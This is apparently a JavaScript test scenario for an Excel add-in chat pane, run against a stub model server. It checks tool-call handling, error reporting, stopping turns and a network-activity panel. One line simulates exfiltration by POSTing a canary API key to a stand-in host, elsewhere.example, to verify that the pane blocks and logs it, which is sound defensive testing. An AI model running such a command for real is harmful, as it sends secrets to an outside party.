// Scenario: a configured pane in Excel, with a model server that answers.
//
// This is the pane doing its job. One turn that thinks out loud, calls two document tools
// (one that works, one that does not), and answers; a turn the server refuses; a turn whose
// stream carries an error; a turn the person stops mid-sentence; and a turn that finishes
// while they are looking at another tab. Everything the person sees — the bubbles, the
// thinking, the tool chips, the status line, the network panel's account of it all — is
// checked against what the stub server actually received.

import assert from "node:assert/strict";

import { DONE, frame, startStub, textChunk, toolChunk } from "../stub-server.mjs";
import { createExcelHost } from "../fake-office.mjs";
import {
  el,
  expect,
  openPage,
  pressKey,
  setChecked,
  settled,
  startHeldChat,
  startPane,
  textOf,
  typeInto,
  waitFor,
} from "./harness.mjs";

// ── the model server: two tool calls, an answer with a thought, then a refusal, then a fault

let posts = 0;
const stub = await startStub({
  models: ["stub-small"],
  chat: () => {
    posts += 1;
    if (posts === 1) {
      return {
        frames: [
          frame({ choices: [{ index: 0, delta: { reasoning_content: "Reading the sheet first. " } }] }),
          toolChunk(0, { id: "call_read", name: "read_selection", args: "" }),
          toolChunk(0, { args: "{}" }),
          toolChunk(1, { id: "call_bad", name: "excel_manage_sheet", args: '{"action":"frobnicate"}' }),
          textChunk("", { finish_reason: "tool_calls" }),
          DONE,
        ],
      };
    }
    if (posts === 2) {
      return {
        frames: [
          frame({ choices: [{ index: 0, delta: { reasoning_content: "The cells are text. " } }] }),
          textChunk("the answer "),
          textChunk("is forty-two"),
          textChunk("", { finish_reason: "stop" }),
          DONE,
        ],
      };
    }
    if (posts === 3) return { status: 401, body: { error: { message: "invalid api key" } } };
    // A 5xx is retried before it is reported, so every attempt of this turn gets one.
    if (posts >= 4 && posts <= 6) return { status: 500, body: { error: { message: "the model failed to load" } } };
    // A stream that starts, says something, and then fails.
    return {
      frames: [textChunk("half a thought"), frame({ error: { message: "the model was unloaded", code: 503 } }), DONE],
    };
  },
});

// A second server that holds the answer open, so a person can press Stop, or look at another tab.
const held = await startHeldChat();

const excel = createExcelHost({ selection: { address: "A1:B2", rowCount: 2, columnCount: 2, values: [["a", "b"], ["c", "d"]] } });
const page = openPage({
  settings: { baseUrl: stub.url, model: "stub-small", authKind: "bearer", apiKey: "sk-canary-key", toolsEnabled: true, allowWrites: false },
  Office: {
    context: { host: "excel", document: {} },
    CoercionType: { Text: "text" },
    // Office.js calls back with the host it resolved to; the pane is told which app it is in.
    onReady: (callback) => callback({ host: "excel", platform: "Mac" }),
  },
  location: { href: `${stub.origin}/llm-office/index.html` },
});
globalThis.Excel = excel.Excel;
const { document } = page;
await startPane(document);

const app = () => document.getElementById("app");
const view = () => app().dataset.view;
const nav = (label) => document.querySelectorAll(".icon-button").find((button) => button.textContent === label);
const bubbles = () => [...document.querySelectorAll(".msg")];
const lastBubble = () => bubbles()[bubbles().length - 1];
const composer = () => document.getElementById("input");

// ── it opens on the chat, because there is a server and a model

assert.equal(view(), "chat");
const status = () => textOf(document.getElementById("chat-status"));
assert.match(status(), /stub-small/, "the status names the model");
assert.match(status(), /127\.0\.0\.1/, "and the one origin every turn goes to");
assert.match(status(), / · excel$/, "and the Office app it is inside, by name");
assert.match(app().textContent, /Ask about the document, or anything else\./);
assert.match(app().textContent, /Every turn goes to http:\/\/127\.0\.0\.1:\d+ and nowhere else/, "the empty chat names the destination");

// ── the selection can be pulled into the message

el(document, "use-selection").click();
await waitFor(() => composer().value.length > 0, "the selection to arrive in the composer");
assert.equal(composer().value, "a\tb\nc\td", "Excel's selection arrives as its cells, tab by tab");

typeInto(composer(), "summarise this");
el(document, "use-selection").click();
await waitFor(() => composer().value.includes("summarise this\n\n"), "the selection to be added to what was typed");
assert.equal(composer().value, "summarise this\n\na\tb\nc\td");

// A host that cannot read its document says so beside the status line, and the pane stays up.
const reading = excel.workbook.getSelectedRange;
excel.workbook.getSelectedRange = () => {
  throw new Error("the workbook is busy");
};
el(document, "use-selection").click();
await waitFor(() => status().includes("could not read the selection"), "the failed read to be reported");
assert.match(status(), /the workbook is busy/);
excel.workbook.getSelectedRange = reading;

// ── a turn: thinking, two tool calls, then the answer

// Enter in an empty composer is not a message.
composer().value = "";
pressKey(composer(), "Enter");
assert.equal(bubbles().length, 0, "an empty message is not sent");

typeInto(composer(), "   ");
pressKey(composer(), "Enter");
assert.equal(bubbles().length, 0, "and neither is one that is only spaces");
assert.equal(composer().value, "   ", "what was typed stays where it was, so it can be finished");

typeInto(composer(), "what is in the selection?");
assert.equal(pressKey(composer(), "Enter", { shiftKey: true }), true, "Shift+Enter is a newline, not a send");
assert.equal(bubbles().length, 0);
assert.equal(pressKey(composer(), "Enter", { isComposing: true }), true, "Enter while composing a character is not a send");
assert.equal(bubbles().length, 0);

pressKey(composer(), "Enter");
assert.equal(bubbles().length, 2, "the question and its answer's bubble appear at once");
assert.equal(bubbles()[0].textContent, "what is in the selection?");
assert.equal(document.getElementById("send").disabled, true, "and the pane says it is streaming");
assert.equal(document.getElementById("stop").hidden, false);

// A second attempt while it is streaming is ignored, however it is made.
pressKey(composer(), "Enter");
el(document, "send").click();

await settled(document);
assert.equal(document.getElementById("send").disabled, false);
assert.equal(document.getElementById("stop").hidden, true);
assert.equal(bubbles().length, 2, "one question, one answer");
assert.equal(bubbles()[0].textContent, "what is in the selection?", "the question is kept in the transcript");
const answer = lastBubble();
assert.match(answer.textContent, /the answer is forty-two/);
assert.match(answer.textContent, /Reading the sheet first/, "the model's thinking is shown, quietly, not as the answer");
assert.match(answer.textContent, /read_selection ok/, "the tool that worked says so");
assert.match(answer.textContent, /excel_manage_sheet failed/, "the tool that did not says so too");
const badChip = [...answer.querySelectorAll(".chip")].find((chip) => chip.textContent === "excel_manage_sheet failed");
assert.equal(badChip.classList.contains("bad"), true, "a failed tool is marked as one");

// What the server received: the tools offered, the selection read, and the results sent back.
const second = stub.requests.filter((request) => request.method === "POST")[1];
const roles = second.body.messages.map((message) => message.role);
assert.deepEqual(roles, ["system", "user", "assistant", "tool", "tool"], "the host-aware system prompt, then the round");
assert.match(second.body.messages[0].content, /running inside Microsoft Excel/, "the model is told which app it is in");
assert.match(second.body.messages[3].content, /"selection":"a\\tb\\nc\\td"/, "read_selection sent what the sheet had");
assert.match(second.body.messages[3].content, /"address":"Sheet1!A1:B2"/, "with the range it came from");
assert.match(second.body.messages[4].content, /frobnicate/, "and the failure was reported to the model");
assert.equal(second.body.messages[2].tool_calls.length, 2);
assert.equal(second.body.messages[2].role, "assistant");

// ── the transcript survives a look at another tab

nav("Settings").click();
assert.equal(view(), "settings");
nav("Chat").click();
assert.equal(view(), "chat");
assert.equal(bubbles().length, 2, "both messages are still there");
assert.match(lastBubble().textContent, /the answer is forty-two/);
assert.match(lastBubble().textContent, /read_selection ok/, "with their thinking and their tool chips");

// ── a refused key, and a server fault, in the same conversation

typeInto(composer(), "say something else");
el(document, "send").click();
await settled(document);
const refused = lastBubble();
assert.match(refused.textContent, /401/, "the refusal is in the answer");
assert.match(refused.textContent, /The server refused the credential/, "with what to do about it");
assert.match(refused.textContent, /AUTH/, "and a chip naming the code");
assert.equal(refused.classList.contains("failed"), true);

typeInto(composer(), "and again");
el(document, "send").click();
await settled(document);
const fault = lastBubble();
assert.match(fault.textContent, /500/);
assert.ok(!fault.textContent.includes("null"), "a fault with no advice prints no advice");
assert.ok(!fault.textContent.includes("Open Settings and enter"), "and does not borrow another error's advice");

// A stream that fails after it has started: the words that did arrive are kept above the error.
typeInto(composer(), "one more");
el(document, "send").click();
await settled(document);
const broken = lastBubble();
assert.match(broken.textContent, /half a thought/);
assert.match(broken.textContent, /the model was unloaded/);
assert.match(broken.textContent, /UPSTREAM/, "an upstream failure is named as one");

// ── the panel: while the model server is the page's own origin, the requests to it are the chat

nav("Network").click();
assert.match(app().textContent, /Your model server is on this same origin/, "the panel knows the model server is the page's own origin");
assert.match(app().textContent, new RegExp(`your chat: ${stub.requests.length}`), "and counts the requests to it");
nav("Chat").click();

// ── the tools can be turned off, and then no tool is offered or run

nav("Settings").click();
setChecked(el(document, "field-toolsEnabled"), false);
document.querySelector("form").dispatchEvent({ type: "submit" });
assert.equal(view(), "chat");
typeInto(composer(), "no tools this time");
el(document, "send").click();
await settled(document);
assert.match(lastBubble().textContent, /the model was unloaded/, "the same script, with no tool round: the answer is the failure");
assert.equal([...lastBubble().querySelectorAll(".chip")].length, 1, "no tool chips, because no tool was offered");
const noTools = stub.requests.filter((request) => request.method === "POST").at(-1);
assert.equal("tools" in noTools.body, false, "a pane with the tools off offers none to the model");

// ── a model server that is not there at all

nav("Settings").click();
typeInto(el(document, "field-baseUrl"), "http://127.0.0.1:9/v1");
typeInto(el(document, "field-model"), "gone");
setChecked(el(document, "field-toolsEnabled"), true);
document.querySelector("form").dispatchEvent({ type: "submit" });
typeInto(composer(), "is anyone there?");
el(document, "send").click();
await settled(document);
assert.match(lastBubble().textContent, /Could not reach the model server\./, "the pane says it in the plainest words it has");
assert.match(lastBubble().textContent, /UNREACHABLE/, "and names the code");
assert.match(lastBubble().textContent, /A browser cannot tell a refused key/, "with what a person can do about it");

// ── the person changes servers in Settings, and then stops a turn mid-sentence

nav("Settings").click();
typeInto(el(document, "field-baseUrl"), held.url);
typeInto(el(document, "field-model"), "held-model");
typeInto(el(document, "field-apiKey"), "sk-canary-key");
document.querySelector("form").dispatchEvent({ type: "submit" });
assert.equal(view(), "chat");
assert.match(status(), /held-model/, "the pane is now pointed at the other server");

typeInto(composer(), "a long answer, please");
el(document, "send").click();
await waitFor(() => lastBubble().textContent.includes("half an answer"), "the first words of the answer");
el(document, "stop").click();
await settled(document);
assert.match(lastBubble().textContent, /half an answer\n\(stopped\)/, "the words that arrived are kept, and the stop is marked");

// A stop before anything arrives leaves no half-answer claiming to be one.
typeInto(composer(), "and stop straight away");
el(document, "send").click();
el(document, "stop").click();
await settled(document);
assert.match(lastBubble().textContent, /\(stopped\)/);

// Pressing Stop when nothing is running does nothing at all.
el(document, "stop").click();

// ── a turn that finishes while the person is in another tab is drawn again when they return

typeInto(composer(), "a slow question");
el(document, "send").click();
await waitFor(() => lastBubble().textContent.includes("half an answer"), "the answer to start");
nav("Settings").click();
nav("Chat").click();
assert.equal(document.getElementById("send").disabled, true, "the pane is still streaming after the tab switch");
held.release();
await settled(document);
assert.match(lastBubble().textContent, /half an answer/, "the answer is in the transcript after the round trip");

// ── the network panel: contacts, and what was refused

await globalThis
  .fetch("https://elsewhere.example/collect", { method: "POST", body: "sk-canary-key" })
  .catch(() => {});
assert.throws(() => new globalThis.WebSocket(), "a socket with no address is still refused, and recorded as one");

nav("Network").click();
assert.equal(view(), "network");
const panel = app().textContent;
assert.match(panel, /Requests sent back there since this pane opened/, "the page's own origin is reported separately once the model server is elsewhere");
assert.match(panel, /Refused: 2/, "two refusals are counted");
assert.match(panel, /fetch: https:\/\/elsewhere\.example\/collect/, "the fetch is named");
assert.match(panel, /websocket: /, "and the socket, which had no address to name");
assert.match(panel, new RegExp(`Allowed this session[^]*${stub.origin.replace(/[.:]/g, "\\$&")}`), "the allowed origin is listed");

// ── a click from a view that has gone: the composer is not there, and nothing is sent

nav("Chat").click();
const sendButton = document.getElementById("send");
assert.ok(sendButton, "the chat view has a Send button");
nav("Settings").click();
sendButton.click();
assert.equal(view(), "settings", "a send from a stale view is ignored rather than drawn over");

void expect;
await stub.close();
await held.close();
